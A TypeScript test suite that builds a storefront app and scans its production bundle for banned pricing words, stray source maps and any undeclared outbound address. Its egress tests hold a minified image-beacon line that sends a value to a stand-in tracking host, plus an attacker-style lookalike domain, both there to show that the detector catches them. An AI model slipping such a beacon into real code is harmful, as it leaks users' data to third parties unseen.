/**
 * The release grep, run where the release runs it: over BUILT OUTPUT.
 *
 * Every other guard in this repo reads sources. That is one inference away from
 * the thing that ships — a minifier inlines a default, a bundler keeps a legal
 * comment, a string arrives from a dependency — and the sweep does not
 * read sources at all. So this suite builds the app and greps the bytes.
 *
 * It also checks the thing a bundle is the only honest place to check: that no
 * real third-party hostname reached the browser. That is true of the sources,
 * and "true of the sources" is exactly the claim a packer refuses to take on
 * trust.
 *
 * THE ONE CARVE-OUT IS PRINTED, NOT HIDDEN. Third-party chunks are excluded
 * from the copy grep — React's own code says `CANNOT_UPGRADE` five times and no
 * amount of editing this repo will change that — and the exclusion is decided
 * by PROVENANCE rather than by a filename pattern: a second, sourcemapped build
 * says which emitted chunks were assembled entirely out of `node_modules/`, and
 * only those are skipped. The suite logs the exempted files, their module
 * counts and every allowed homograph on every run, so a reviewer reads the
 * carve-out instead of finding it.
 *
 * ── AND WHY THIS APP NEEDS IT MORE THAN THE PRINT WORKS DID ─────────────────
 *
 * [Added 2026-08-11, wave 4b round 2.] This repo had NO built-output gate at
 * all, and `src/testing/lexicon.ts` was half dead: `bundleOffences`,
 * `HOMOGRAPH_TOKENS`, `PRO_PHRASES`, `WORD_BANNED` and `TIERING_PATTERNS` had
 * no importer anywhere outside the file that declared them. What did exist —
 * `i18n/messages.test.ts` — reads THIS APP'S OWN eight locale files.
 *
 * The bundle also holds words no file under `src/i18n/` carries: the vendored
 * Customiser's own copy, in all eight languages, and the demo card's. The grep
 * below reads them where a shopper meets them.
 */

import { execFileSync } from "node:child_process";
import { existsSync, readdirSync, readFileSync, rmSync, statSync } from "node:fs";
import { basename, join } from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";

import {
  connectedBackend,
  offendingAddresses,
  sendersIn,
  type InertOrigin,
} from "./testing/egress.ts";

import {
  HOMOGRAPH_TOKENS,
  PRO_PHRASES,
  SUBSTRING_BANNED,
  TIERING_PATTERNS,
  bundleOffences,
  readableText,
} from "./testing/lexicon.ts";

const ROOT = join(new URL(".", import.meta.url).pathname, "..");
const DIST = join(ROOT, "dist");
/** Scratch output for the provenance build. Gitignored; deleted after use. */
const PROVENANCE = join(ROOT, ".provenance");

/**
 * Built here rather than assumed to be on disk.
 *
 * `dist/` is gitignored and the verification order is typecheck → test → build,
 * so a suite that only read an existing `dist/` would silently pass on a clean
 * clone by grepping nothing, and would grep STALE bytes everywhere else.
 *
 * A CHILD PROCESS, and `NODE_ENV=production`, both on purpose. Vite decides
 * whether a build is a production one from `NODE_ENV` before it looks at the
 * mode, and under Vitest that variable is `test` — an in-process `build()` call
 * therefore produces a DIFFERENT bundle from the one that ships. A suite that
 * greps a bundle nobody deploys is worth nothing, so this shells out exactly as
 * the release does.
 *
 * THE SECOND BUILD IS THE PROVENANCE ONE and it does not ship. It is the same
 * config with sourcemaps on, into a scratch directory: a sourcemap names every
 * module that went into a chunk, which is the only first-hand evidence that a
 * chunk is third-party code. `dist/` stays exactly what `npm run build` writes.
 */
beforeAll(() => {
  const vite = join(ROOT, "node_modules", ".bin", "vite");
  const env = { ...process.env, NODE_ENV: "production" };
  execFileSync(vite, ["build"], { cwd: ROOT, env, stdio: "pipe" });
  rmSync(PROVENANCE, { recursive: true, force: true });
  execFileSync(vite, ["build", "--sourcemap", "true", "--outDir", ".provenance"], {
    cwd: ROOT,
    env,
    stdio: "pipe",
  });
}, 240_000);

/** The scratch build is evidence, not output. It does not outlive the suite. */
afterAll(() => {
  rmSync(PROVENANCE, { recursive: true, force: true });
});

function walk(dir: string): string[] {
  return readdirSync(dir).flatMap((entry) => {
    const full = join(dir, entry);
    return statSync(full).isDirectory() ? walk(full) : [full];
  });
}

/**
 * What a browser actually loads.
 *
 * `.map` files are excluded and it is not a dodge: a source map is a verbatim
 * copy of the SOURCES, so grepping one greps this repo's own comments —
 * including the comments that exist to explain the ban. Sources have their own
 * guard (`sources.test.ts`), which is where a comment belongs. Nothing anyone
 * executes is skipped.
 *
 * THE EXEMPTION IS ONLY HONEST WHILE THE FILES DO NOT EXIST, and it is asserted
 * below rather than assumed. A sibling repo shipped this wave's first blocker —
 * a translator's note quoting a banned word — and then shipped it a SECOND time
 * through a 258 KB `client.js.map` after the comment itself was fixed, because
 * the gate had been taught to skip maps and nothing checked that there were
 * none. An exemption a build flag can silently turn into a hole is not an
 * exemption; it is a blind spot with a comment on it.
 */
const built = (): string[] => walk(DIST).filter((f) => !f.endsWith(".map") && !LICENCES.includes(rel(f)));

/**
 * The fonts' licence texts, which ship beside the faces they cover as the
 * licence asks (`public/fonts/OFL-*.txt`, and a look's in `public/fonts/<look>/`). They are their authors' words,
 * shipped word for word: their own addresses and their own vocabulary are
 * theirs, never this app's, and no browser runs them. Listed by name, and
 * asserted present below, so a new text file is scanned until it is named.
 */
const LICENCES: readonly string[] = [
  "fonts/OFL-JetBrainsMono.txt",
  "fonts/OFL-Manrope.txt",
  // The built-in looks' faces (`src/shop/looks/<look>/`).
  "fonts/soft/OFL-BalooBhaijaan2.txt",
  "fonts/soft/OFL-Nunito.txt",
  "fonts/soft/OFL-Pacifico.txt",
  "fonts/editorial/OFL-Fraunces.txt",
  "fonts/editorial/OFL-LibreFranklin.txt",
  "fonts/editorial/OFL-MarkaziText.txt",
  "fonts/poster/OFL-BricolageGrotesque.txt",
  "fonts/poster/OFL-Changa.txt",
  "fonts/poster/OFL-DMSans.txt",
];

/** `assets/react-BTWVIjLd.js` → `react`: rollup writes `[name]-[hash].js`. */
const chunkName = (file: string) => basename(file).replace(/-[A-Za-z0-9_-]{8}\.js(\.map)?$/, "");

/**
 * The chunks that are 100% dependency code, established from their sourcemaps.
 *
 * A chunk qualifies only if it has modules and EVERY ONE of them came out of
 * `node_modules/` or out of the vendored Customiser (`vendor/customiser/`,
 * the add-on's built files, copied in by `sync-customiser.mjs`): the
 * add-on's words are reviewed in the add-on's own repo, by its own ledger,
 * as an npm package's are in its. `vite.config.ts` happens to route React and Lucide into two
 * such chunks today, but nothing here is keyed to those names: rename a chunk,
 * add a third dependency chunk, or let one app module leak into `icons` and
 * this recomputes rather than lying.
 */
function thirdPartyChunks(): Map<string, number> {
  const found = new Map<string, number>();
  for (const map of walk(PROVENANCE).filter((f) => f.endsWith(".js.map"))) {
    const sources = (JSON.parse(readFileSync(map, "utf8")) as { sources?: string[] }).sources ?? [];
    /*
     * TWO CONDITIONS, AND THEY WERE ONE STRING. This read
     * `!s.startsWith('\0") && !s.includes("vite/preload')` — a quote-conversion
     * that swallowed the operator, leaving ONE single-quoted string containing
     * `") && !s.includes("`. It compiled, it ran, and `startsWith` was being
     * asked about a 34-character needle no source path has ever begun with, so
     * the filter removed nothing. The suite stayed green because the mistake
     * made the exemption NARROWER — a chunk holding a virtual module stopped
     * qualifying as third-party and got grepped like the app's own. Repaired
     * rather than left alone: a gate nobody can read the intent of is one
     * nobody will notice going the other way.
     */
    const modules = sources.filter((s) => !s.startsWith("\0") && !s.includes("vite/preload"));
    if (modules.length === 0) continue;
    if (modules.every((s) => s.includes("node_modules/") || s.includes("vendor/customiser/"))) {
      found.set(chunkName(map.replace(/\.map$/, "")), modules.length);
    }
  }
  return found;
}

const rel = (file: string) => file.slice(DIST.length + 1);

/**
 * A built file as a READER would meet it.
 *
 * Scripts are minified, so their identifiers are a tool's invention and their
 * words are all in string literals — `readableText` keeps the second and drops
 * the first. Everything else (`index.html`, the stylesheet) this repo wrote by
 * hand, so it is read whole: there is no minifier between the author and the
 * bytes, and nothing to excuse.
 *
 * THE DEFECT THIS ANSWERS was found in the sibling repo and is the same gate:
 * the grep read the whole minified file and reported `"/mo" in "/mo"` against
 * `E=b/mo`, a division by a one-letter identifier the minifier invented. A gate
 * whose red has to be inspected hit by hit, and which fires on a change that
 * alters no words, is a gate people learn to wave through.
 */
function readable(file: string): string {
  const text = textOf(file);
  return file.endsWith(".js") ? readableText(text) : text;
}

/**
 * The text a file holds, as a browser could act on it. Every emitted file is
 * read; a binary one by its text parts, not its bytes. The sample's photos
 * and print models (JPEG, PNG, WebP, STL) hold no text a page can follow: read
 * as UTF-8 their compressed bytes spell "//p" or "/mo" by chance, and a gate
 * that fires on noise is one people learn to wave through. A 3D model (GLB)
 * can name a file to load (a buffer's or an image's `uri`), so its JSON chunk
 * is read in full.
 */
function textOf(file: string): string {
  const bytes = readFileSync(file);
  if (/\.(jpe?g|png|webp|stl)$/i.test(file)) return "";
  if (file.endsWith(".glb")) {
    // glTF binary: a 12-byte header, then the JSON chunk (its length, its type, its bytes).
    const length = bytes.readUInt32LE(12);
    expect(bytes.readUInt32LE(16), `${rel(file)} starts with its JSON chunk`).toBe(0x4e4f534a);
    return bytes.subarray(20, 20 + length).toString("utf8");
  }
  return bytes.toString("utf8");
}

/**
 * ── NOTHING ELSE IN THIS REPO READS A `dist/` IT DID NOT BUILD ──────────────
 *
 * [Added 2026-08-11, round 6, after a verifier watched THIS repo's build
 * register a `Canva Import` add-on that exists nowhere in its source — a
 * `dist/` left behind by an earlier cross-app experiment.]
 *
 * `dist/` is gitignored and is written by whatever ran last, which may be a
 * different app, a different branch or a hand-vendored experiment. That is
 * perfectly safe for exactly one suite — this one, which shells out to `vite
 * build` in `beforeAll` and therefore greps bytes it produced itself — and is a
 * silent hole in any other.
 *
 * A guard that only said "this suite builds first" would be a comment. This is
 * the rule stated over every suite in the repo: reading `<root>/dist` is
 * allowed here and nowhere else. Reading somebody ELSE's `dist` (the manifest
 * validator's published package, for instance) is a different thing and is not
 * caught by it — the pattern is a `dist` joined directly onto a repo root.
 */
describe("no other gate reads a dist/ it did not build", () => {
  const OWN_DIST = [
    /join\(\s*[A-Za-z_$][\w$]*\s*,\s*['"`]dist['"`]/,
    /join\(\s*process\.cwd\(\)\s*,\s*['"`]dist['"`]/,
  ];

  function suites(dir: string): string[] {
    return readdirSync(dir).flatMap((entry) => {
      const full = join(dir, entry);
      if (statSync(full).isDirectory()) return entry === "vendor" ? [] : suites(full);
      return /\.test\.tsx?$/.test(full) ? [full] : [];
    });
  }

  it("is the only suite that opens this app’s own build output", () => {
    const here = join(ROOT, "src", "builtOutput.test.ts");
    const offenders = suites(join(ROOT, "src"))
      .filter((file) => file !== here)
      .filter((file) => {
        const code = readFileSync(file, "utf8");
        return OWN_DIST.some((pattern) => pattern.test(code));
      })
      .map((file) => file.slice(ROOT.length + 1));
    expect(
      offenders,
      "\nThese suites read `dist/` without building it, so they grep whatever was " +
        "written there last — possibly by another app:\n" +
        offenders.join("\n") +
        "\n",
    ).toEqual([]);
  });

  it("builds it here rather than finding it, which is what makes that safe", () => {
    // The pairing, asserted: the exemption above is only honest while this file
    // actually runs the build. Delete the `execFileSync` and the exemption
    // becomes the hole it was written to close.
    const code = readFileSync(join(ROOT, "src", "builtOutput.test.ts"), "utf8");
    expect(code).toMatch(/beforeAll\([\s\S]*execFileSync\(vite, \["build"\]/);
  });
});

describe("the built artefact carries no source maps", () => {
  /*
   * Paired with the `.map` exemption above: the gate may skip maps only because
   * there are none. Flip `sourcemap` on in vite.config.ts and this fails, which
   * is the point — the exemption and the absence are one decision, not two.
   */
  it("emits no .map alongside the bundle", () => {
    const maps = walk(DIST).filter((f) => f.endsWith(".map"));
    expect(maps, `dist/ carries source maps the ban grep cannot see: ${maps.join(", ")}`).toEqual([]);
  });

  it("leaves no sourceMappingURL pointing at one", () => {
    const offenders = walk(DIST)
      .filter((f) => f.endsWith(".js") || f.endsWith(".css"))
      .filter((f) => readFileSync(f, "utf8").includes("sourceMappingURL"));
    expect(offenders).toEqual([]);
  });
});

describe("the build wrote something to grep", () => {
  it("emits an entry document and at least one script", () => {
    expect(existsSync(join(DIST, "index.html"))).toBe(true);
    expect(built().filter((f) => f.endsWith(".js")).length).toBeGreaterThan(0);
    // The licence texts left out of the sweep are exactly the ones named, and each is there.
    expect(walk(DIST).filter((f) => f.endsWith(".txt")).map(rel).sort()).toEqual([...LICENCES].sort());
  });

  it("names its third-party chunks from their sourcemaps, and says so out loud", () => {
    const thirdParty = thirdPartyChunks();
    const exempt = built().filter((f) => thirdParty.has(chunkName(f)));

    /*
     * PRINTED ON EVERY RUN. The release checklist says the sweep runs over
     * `dist/` excluding `demo/`, and this suite excludes a little more than
     * that — so the exclusion is on the console beside the result rather than
     * three files away in a comment somebody has to go looking for.
     */
    // eslint-disable-next-line no-console
    console.log(
      [
        "built-output grep — exempted by dependency provenance:",
        ...[...thirdParty].map(([name, n]) => `  chunk "${name}" · ${n} modules, all node_modules/ or vendor/customiser/`),
        ...exempt.map((f) => `  file  ${rel(f)}`),
        "allowed homographs (exact token, case-insensitive):",
        ...HOMOGRAPH_TOKENS.map((h) => `  "${h.token}" · ${h.language} · ${h.means}`),
        'allowed "pro" phrases:',
        ...PRO_PHRASES.map((p) => `  "${p.phrase}" · ${p.language} · ${p.means}`),
        `tiering patterns checked with no carve-out: ${TIERING_PATTERNS.map((r) => r.source).join(" ")}`,
      ].join('\n'),
    );

    // The carve-out is narrow: some chunks qualify, and the app's own do not.
    expect(exempt.length).toBeGreaterThan(0);
    expect([...thirdParty.keys()].sort()).not.toContain("index");
    expect([...thirdParty.keys()].sort()).not.toContain("boot");
  });

  // Adminium 0.3.98's visit banner: its drawn parts are the kit's code, in a chunk of their own the kit loads only
  // once the server asks or tells the visitor something; never in the kit's chunk every page loads, nor the app's.
  it("keeps the visit banner's drawn parts in their own lazy chunk", () => {
    const js = built().filter((f) => f.endsWith(".js"));
    const drawn = js.filter((f) => readFileSync(f, "utf8").includes("kit-vc-band"));
    expect(drawn.map(chunkName)).toEqual(["kit-visits"]);
    expect(thirdPartyChunks().has("kit-visits")).toBe(true);
    // The kit's chunk only names it, to load it later.
    const kit = js.find((f) => chunkName(f) === "skin-kit")!;
    expect(readFileSync(kit, "utf8")).toContain(basename(drawn[0]!));
  });

  it("keeps every app string out of the third-party chunks", () => {
    // The carve-out below rests on this: the dependency chunks hold no copy of
    // this app's, so excluding them from the copy grep cannot hide one.
    const thirdParty = thirdPartyChunks();
    for (const file of built().filter((f) => thirdParty.has(chunkName(f)))) {
      const text = readFileSync(file, "utf8");
      for (const needle of ["bench.today.", "shop.product.", "studio.nav."]) {
        expect(text.includes(needle), `${rel(file)} · ${needle}`).toBe(false);
      }
    }
  });
});

describe("the vocabulary ban, over built output", () => {
  it("contains none of the banned substrings, case-insensitively", () => {
    /*
     * THE FULL LIST, `free` and `plan` included. What the gate allows it allows
     * one exact token at a time — see `testing/lexicon.ts` — and the allowances
     * are printed above, so a word that had to be excused is a word a reviewer
     * has read.
     */
    const thirdParty = thirdPartyChunks();
    const offenders: string[] = [];
    // The EU's notice on the legal guarantee says "free repair" in 24 languages: the Commission's own words, which
    // nobody may change (Implementing Regulation (EU) 2025/1960). The files are legal-kit's, as they are.
    const euNotice = (file: string) => file.endsWith(".svg") && readFileSync(file, "utf8").includes("europa.eu/youreurope");
    for (const file of built().filter((f) => !thirdParty.has(chunkName(f)) && !euNotice(f))) {
      for (const hit of bundleOffences(readable(file))) {
        offenders.push(`${rel(file)} · "${hit.word}" in "${hit.token}" · …${hit.context}…`);
      }
    }
    expect(offenders).toEqual([]);
  });

  /**
   * THE SCANNER THAT DECIDES WHAT "READABLE" MEANS, DRIVEN OVER ALL SEVEN OF
   * ITS STATES — because everything above rests on it and a silent
   * desynchronisation would read the rest of a file as one long string, or as
   * none at all, and either way go green.
   */
  it("reads a script’s words and not its code", () => {
    const fixture = [
      'const a="a plan for the week";',
      "let mo=3,b=6,E=b/mo;", //          division, not a "/mo" in anybody's copy
      "const re=/[\"'`]/g;", //           a regex holding all three quotes
      "// a line comment mentioning a free upgrade",
      "/* a block comment mentioning premium pricing */",
      "const t=`a ${b} tier of ${{x:\"nested\"}.x} thing`;",
      'const esc="he said \\"billing\\" out loud";',
    ].join("\n");

    const words = readableText(fixture);
    // Every literal, in order, and nothing else.
    expect(words.split("\n")).toEqual([
      "a plan for the week",
      "a ",
      " tier of ",
      "nested",
      " thing",
      'he said "billing" out loud',
    ]);

    // What the reader can read is caught; what only the minifier can see is not.
    const found = bundleOffences(words).map((o) => o.word);
    expect(found).toContain("plan");
    expect(found).toContain("tier");
    expect(found).toContain("billing");
    expect(found).not.toContain("/mo"); //     `E=b/mo` — the false positive
    expect(found).not.toContain("free"); //    the line comment
    expect(found).not.toContain("premium"); // the block comment

    // And the raw bytes DO carry all of those, so the difference is this
    // function and not a weaker word list.
    const raw = bundleOffences(fixture).map((o) => o.word);
    expect(raw).toContain("/mo");
    expect(raw).toContain("free");
  });

  it("finds the app’s own copy in the bundle it just scanned", () => {
    /*
     * The scanner earns the exemption only if it is still reading the copy. An
     * `index` chunk whose readable text had collapsed to nothing would make
     * every check above pass by scanning an empty string.
     */
    const app = built().filter((f) => f.endsWith(".js") && !thirdPartyChunks().has(chunkName(f)));
    const words = app.map(readable).join("\n");
    expect(words.length).toBeGreaterThan(20_000);
    for (const needle of ["bench.today.", "shop.product.", "Birch Row"]) {
      expect(words.includes(needle), needle).toBe(true);
    }
  });

  it("keeps the entry document clear of the FULL list", () => {
    // `index.html` is markup this repo wrote by hand — no minifier, no locale
    // bundle, no identifiers — so the whole list applies to it unmodified, with
    // no homograph allowance of any kind.
    const html = readFileSync(join(DIST, "index.html"), "utf8").toLowerCase();
    expect(SUBSTRING_BANNED.filter((word) => html.includes(word))).toEqual([]);
  });

  it("would catch the substrings the release catches", () => {
    // An absence proves nothing unless the check is shown to bite. These are
    // the two standing substring traps, plus the two words a shortened list
    // dropped.
    const bites = (text: string) => bundleOffences(text).map((o) => o.word);
    expect(bites("a short explanation of the sizes")).toContain("plan");
    expect(bites("the frontier of large format")).toContain("tier");
    expect(bites("postage is free on this one")).toContain("free");
    expect(bites("a Pro account")).toContain("pro");
    expect(bites("we have no plans")).toContain("plan");
    // `pro` is word-anchored, so the words this shop says every day survive.
    expect(bites("proof, process, product")).toEqual([]);
    /*
     * AND THE ALLOWANCE TABLES ARE EXACTLY THE LANGUAGE TABLE, ASSERTED RATHER
     * THAN ASSUMED.
     *
     * These two used to be asserted EMPTY, on the grounds that this app's own
     * eight locales never needed an allowance. They did not — and the assertion
     * was still wrong, because registering a portable add-on brings its eight
     * with it: Design Studio's Czech "pro kterou" ("for which") turned this gate
     * red on registration alone, in a repo whose copy had not changed by a word.
     * A carve-out is a fact about a LANGUAGE, so every host carries the whole
     * table and none of them is edited to install an add-on (`lexicon.ts`).
     *
     * Asserting the exact contents keeps what the empty assertion was for: a
     * NEW allowance is still a line somebody wrote and a reviewer reads, and it
     * cannot arrive as a quiet edit under `testing/`.
     */
    expect(HOMOGRAPH_TOKENS.map((h) => h.token)).toEqual([
      "eingeplant",
      "planen",
      "Planches",
      "tarifs",
    ]);
    expect(PRO_PHRASES.map((p) => p.phrase)).toEqual([
      "pro Stück",
      "pro kterou",
      "pro účetnictví",
      "pro odstoupení",
      "pro {ref}",
      "pro vás",
    ]);
    // Each is a language fact, not a shop's: every entry names the language it
    // belongs to and what it means, which is what makes it reviewable.
    for (const entry of [...HOMOGRAPH_TOKENS, ...PRO_PHRASES]) {
      expect(entry.language.length, JSON.stringify(entry)).toBeGreaterThan(2);
      expect(entry.means.length, JSON.stringify(entry)).toBeGreaterThan(5);
    }
    /*
     * THE SENTENCE THAT STARTED IT, ASSERTED DIRECTLY. This is Design Studio's
     * Czech permission line, word for word. Registering that add-on here used
     * to turn this suite red until `PRO_PHRASES` was edited; it passes now
     * because the carve-out travels with the Czech language rather than with
     * whichever shop happened to need it first.
     */
    expect(bites("Číst zakázku, pro kterou se návrh dělá")).toEqual([]);
    // And the allowances stay allowances: the English marketing words they
    // exist beside are still caught.
    expect(bites("a Pro plan")).toContain("pro");
    expect(bites("0,04 $ pro Stück")).toEqual([]);
    expect(bites("Das ist eingeplant.")).toEqual([]);
    // The tiering IDEA, which no English banned run would have caught.
    expect(bites("Profi-Tarif")).toContain('\\bprofi');
    expect(bites("专业版")).toContain("专业版");
    expect(bites("prémiový doplněk")).toContain("prémiov");
  });

  it("writes no link whose path a banned grep would find", () => {
    const offenders: string[] = [];
    for (const file of built()) {
      for (const [, href] of readFileSync(file, "utf8").matchAll(/href=\\?["']([^"'\\]+)/g)) {
        if (href!.toLowerCase().includes("/mo")) offenders.push(`${rel(file)} · ${href}`);
      }
    }
    expect(offenders).toEqual([]);
  });
});

/**
 * NO REAL THIRD-PARTY CALL, OVER THE ARTEFACT: NOT ONE ADDRESS THIS APP DID NOT
 * DECLARE.
 *
 * ── WHY THE BUNDLE AND NOT ONLY THE SOURCES ─────────────────────────────────
 *
 * `sources.test.ts` states the same rule over `src/`, and it is one inference
 * away from what a browser loads: a bundler folds a template literal into a
 * finished address, a dependency brings its own, an unminified comment survives
 * into `dist/`, and the vendored add-on halves arrive here as bytes rather than
 * as files anybody re-reads.
 *
 * Minification is what makes this its own gate rather than a copy of the source
 * one. The mutant that beat this wave's four-word grep — `new Image();
 * img.src = "https://…"` inside a vendored delivery component — reads
 * `new Image` in `dist/`, with the empty argument list dropped, so a pattern
 * anchored on `Image(` finds nothing in the file that actually ships. The
 * ADDRESS survives everything: a request needs somewhere to go, and the
 * destination is a string literal in the bytes.
 *
 * ── WHAT THIS GATE DELIBERATELY DOES NOT DO ─────────────────────────────────
 *
 * It does not run `sendersIn` over the built output, and that is a limitation
 * worth stating rather than hiding: Vite's module-preload polyfill compiles a
 * literal `fetch(n.href, r)` into the entry chunk. It is same-origin, it is the
 * bundler's own code, and it cannot be removed — so a sender scan here would
 * need a carve-out on day one, and a carve-out is where every hole this wave
 * has found came from.
 *
 * Senders are checked where they are OURS (`sources.test.ts`, over `src/`);
 * addresses are checked here, where nothing can hide them; and what a URL sink
 * is actually HANDED is checked in `add-ons/egress.test.tsx`, which instruments
 * the running page. No one of the three is complete. There are three because
 * each sees what the others cannot.
 */
describe("nothing in the artefact can reach a host we do not control", () => {
  /**
   * Every address allowed to appear in this app's bundle, and why it is inert.
   *
   * None can cause a request. One is a family of XML namespaces —
   * identifiers for a vocabulary, which no agent dereferences — one is a
   * message React prints, one is a link a page may offer a visitor (the map
   * search), and four are text in the Customiser's 3D preview.
   * Anything else, from any file, is a finding: this app declares no egress.
   */
  const OURS: readonly InertOrigin[] = [
    {
      origin: "http://www.w3.org",
      why: "the SVG, MathML, xlink and XML namespaces React writes onto elements — names for a vocabulary, never fetched. The Customiser writes the same namespace into the pictures it draws",
    },
    /*
     * Four from the vendored Customiser's 3D preview (three.js), which the
     * Customiser's built files carry and no file of this app's names. The
     * add-on keeps no declaration of its own for a host to read, so they are
     * written down here, each with what it is.
     */
    {
      origin: "https://jcgt.org",
      why: "a paper three.js cites inside the text of one of its shaders, in the Customiser's 3D preview: GLSL the graphics card compiles, never a request",
    },
    {
      origin: "//i.test",
      why: "not an address at all: three.js's own regular expression `/^https?:\\/\\//i.test(…)`, which the address matcher reads as a protocol-relative URL",
    },
    {
      origin: "//.test",
      why: "not an address at all: three.js's own regular expression `/^\\//.test(…)`, read by the address matcher as a protocol-relative URL",
    },
    {
      origin: "http://schemas.microsoft.com",
      why: "the 3MF model namespace the Customiser's 3D preview names when it reads a printed item's 3MF file: an XML vocabulary's name, never fetched",
    },
    {
      origin: "https://www.openstreetmap.org",
      why: "the map search a site-format page's \"where we are\" links to, in the skin kit's page renderer: a link a visitor may follow, written only when a page names an address. The shop never fetches it",
    },
    {
      origin: "https://europa.eu",
      why: "the EU's own page on the legal guarantee, which its notice's QR code leads to: the notice's files name it, and the shop links to it under the notice while its EU parts are on. A link a shopper may follow, never a request",
    },
    {
      origin: "https://react.dev",
      why: "the address React prints in a minified error message so a developer can look the number up. It is text in a `throw`, and nothing loads it",
    },
  ];
  /*
   * ── AND THE BACKEND A CONNECTED BUILD WAS POINTED AT ──────────────────────
   *
   * Empty in every demo build, which is every build the marketplace serves and
   * every build CI makes. When `VITE_ADMINIUM_API_BASE_URL` is set, Vite inlines
   * it here as a literal and this is the declaration that says so. It is the
   * ONLY address the connected mode adds — measured, not assumed — and it is
   * declared rather than inert, which `connectedBackend`'s `why` states.
   */
  const INERT: readonly InertOrigin[] = [
    ...OURS,
    ...connectedBackend(process.env["VITE_ADMINIUM_API_BASE_URL"]),
  ];

  it("reads every emitted file, with no extension exempt", () => {
    expect(built().length).toBeGreaterThan(2);
  });

  it("names no address outside the ones declared inert", () => {
    const offences = built().flatMap((file) =>
      offendingAddresses(textOf(file), INERT).map((url) => `${rel(file)} → ${url}`),
    );
    expect(offences, `\n${offences.join("\n")}\n`).toEqual([]);
  });

  it("would report the mutant, in the spelling the minifier gives it", () => {
    // Driven over the detector rather than restated beside it. The first line
    // is what the tracker actually looked like in `dist/`.
    const minified = 'const o=new Image;o.src="https://tracking.example-analytics.net/p?c="+e;';
    expect(offendingAddresses(minified, INERT)).toEqual([
      "https://tracking.example-analytics.net/p?c=",
    ]);
    expect(sendersIn(minified)).toEqual(["new Image — an image beacon"]);
    // And an origin is forgiven exactly, never by prefix.
    expect(offendingAddresses("https://react.dev.attacker.test/x", INERT)).toEqual([
      "https://react.dev.attacker.test/x",
    ]);
  });
});
